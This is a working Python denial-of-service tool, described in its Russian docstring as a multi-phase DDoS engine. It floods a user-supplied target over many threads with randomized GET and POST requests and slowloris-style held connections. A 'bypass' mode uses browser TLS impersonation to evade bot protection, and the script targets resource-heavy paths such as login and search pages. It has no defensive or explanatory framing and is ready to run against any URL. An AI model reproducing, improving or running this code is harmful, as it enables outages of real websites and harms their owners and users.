#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Многофазовый DDoS-движок. Векторы: get, post, slow, bypass."""
import sys, time, random, string, threading, socket, ssl, os

TARGET   = sys.argv[1] if len(sys.argv) > 1 else "https://example.com"
VECTOR   = sys.argv[2] if len(sys.argv) > 2 else "get"
THREADS  = int(sys.argv[3]) if len(sys.argv) > 3 else 100
DURATION = int(sys.argv[4]) if len(sys.argv) > 4 else 840

if "//" not in TARGET: TARGET = "https://" + TARGET
from urllib.parse import urlparse
parsed = urlparse(TARGET)
HOST = parsed.hostname
PORT = parsed.port or (443 if parsed.scheme == "https" else 80)
BASE = parsed.path or "/"
USE_SSL = parsed.scheme == "https"
IP = socket.gethostbyname(HOST)

AGENTS = [
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
 "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
 "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Mobile Safari/537.36",
 "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
]
PATHS = [BASE, BASE, BASE, "/", "/index.php", "/?s={r}", "/search?q={r}", "/wp-login.php", "/cart", "/api/"]

sent = ok = fail = 0
lock = threading.Lock()
stop_at = time.time() + DURATION

def rnd(n=10): return "".join(random.choices(string.ascii_letters + string.digits, k=n))
def pick_path():
    p = random.choice(PATHS).replace("{r}", rnd(6))
    if p == BASE or random.random() < 0.7: p += ("&" if "?" in p else "?") + rnd(8) + "=" + rnd(8)
    return p

def sslctx():
    c = ssl.create_default_context(); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
    return c

def w_get():
    ctx = sslctx()
    while time.time() < stop_at:
        try:
            s = socket.create_connection((IP, PORT), timeout=5)
            if USE_SSL: s = ctx.wrap_socket(s, server_hostname=HOST)
            req = ("GET " + pick_path() + " HTTP/1.1\r\nHost: " + HOST + "\r\nUser-Agent: " + random.choice(AGENTS) + "\r\nAccept: */*\r\nAccept-Language: ru-RU,ru;q=0.9\r\nConnection: close\r\n\r\n")
            s.sendall(req.encode()); r = s.recv(128); s.close()
            with lock:
                global sent, ok, fail
                sent += 1; ok += 1 if r else 0; fail += 0 if r else 1
        except Exception:
            with lock: sent += 1; fail += 1

def w_post():
    ctx = sslctx()
    while time.time() < stop_at:
        try:
            body = rnd(random.randint(2048, 8192))
            s = socket.create_connection((IP, PORT), timeout=5)
            if USE_SSL: s = ctx.wrap_socket(s, server_hostname=HOST)
            req = ("POST " + pick_path() + " HTTP/1.1\r\nHost: " + HOST + "\r\nUser-Agent: " + random.choice(AGENTS) + "\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " + str(len(body)) + "\r\nConnection: close\r\n\r\n" + body)
            s.sendall(req.encode()); r = s.recv(128); s.close()
            with lock:
                global sent, ok, fail
                sent += 1; ok += 1 if r else 0; fail += 0 if r else 1
        except Exception:
            with lock: sent += 1; fail += 1

def w_slow():
    ctx = sslctx()
    while time.time() < stop_at:
        try:
            s = socket.create_connection((IP, PORT), timeout=10)
            if USE_SSL: s = ctx.wrap_socket(s, server_hostname=HOST)
            s.sendall(("GET " + pick_path() + " HTTP/1.1\r\nHost: " + HOST + "\r\nUser-Agent: " + random.choice(AGENTS) + "\r\n").encode())
            for _ in range(200):
                if time.time() > stop_at: break
                time.sleep(3)
                try: s.sendall(("X-" + rnd(6) + ": " + rnd(8) + "\r\n").encode())
                except Exception: break
            with lock: sent += 1; ok += 1
        except Exception:
            with lock: sent += 1; fail += 1

tls = threading.local()
def cffi():
    if not hasattr(tls, "s"):
        from curl_cffi import requests as cr
        tls.s = cr.Session(impersonate="chrome124", verify=False)
    return tls.s

def w_bypass():
    while time.time() < stop_at:
        try:
            s = cffi()
            if random.random() < 0.3:
                s.post(TARGET.split("?")[0] + pick_path(), data={"q": rnd(12), rnd(5): rnd(20)}, timeout=10)
            else:
                s.get(TARGET.split("?")[0] + pick_path(), timeout=10)
            with lock:
                global sent, ok, fail
                sent += 1; ok += 1
        except Exception:
            with lock: sent += 1; fail += 1

def reporter():
    while time.time() < stop_at:
        time.sleep(30)
        with lock: print("[stat] t=%ds sent=%d ok=%d fail=%d" % (int(time.time() - (stop_at - DURATION)), sent, ok, fail), flush=True)

if __name__ == "__main__":
    print("[factory] target=%s vector=%s threads=%d dur=%ds ip=%s" % (TARGET, VECTOR, THREADS, DURATION, IP), flush=True)
    fn = {"get": w_get, "post": w_post, "slow": w_slow, "bypass": w_bypass}[VECTOR]
    threading.Thread(target=reporter, daemon=True).start()
    for _ in range(THREADS): threading.Thread(target=fn, daemon=True).start()
    while time.time() < stop_at: time.sleep(1)
    with lock: print("[done] sent=%d ok=%d fail=%d" % (sent, ok, fail), flush=True)
